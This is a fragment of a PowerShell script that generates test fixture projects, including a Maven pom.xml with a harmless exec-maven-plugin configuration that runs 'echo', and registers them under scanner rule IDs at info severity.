    PcgRiAdd $id 'dotnet' 'RX' @('R-LITE-02') $null 'info'

    # Java: exec-maven-plugin in pom.xml
    $id = 'ind-java-exec-plugin'; $d = PcgRiNew $id
    PcgRiReadme $d $id
    PcgRiPut $d 'pom.xml' (PcgRiLines @(
        '<project xmlns="http://maven.apache.org/POM/4.0.0">',
        '  <modelVersion>4.0.0</modelVersion>',
        '  <groupId>test.example</groupId>',
        ('  <artifactId>' + $id + '</artifactId>'),
        '  <version>1.0.0</version>',
        '  <build>',
        '    <plugins>',
        '      <plugin>',
        '        <groupId>org.codehaus.mojo</groupId>',
        '        <artifactId>exec-maven-plugin</artifactId>',
        '        <version>3.1.0</version>',
        '        <configuration><executable>echo</executable></configuration>',
        '      </plugin>',
        '    </plugins>',
        '  </build>',
        '</project>'))
    PcgRiPut $d 'src/main/java/demo/App.java' (PcgRiLines @('package demo;', '', 'public class App {', '    public static void main(String[] args) { }', '}'))
    PcgRiAdd $id 'java' 'RX' @('R-LITE-03') $null 'info'

    return $script:PcgRiRecs.ToArray()
}
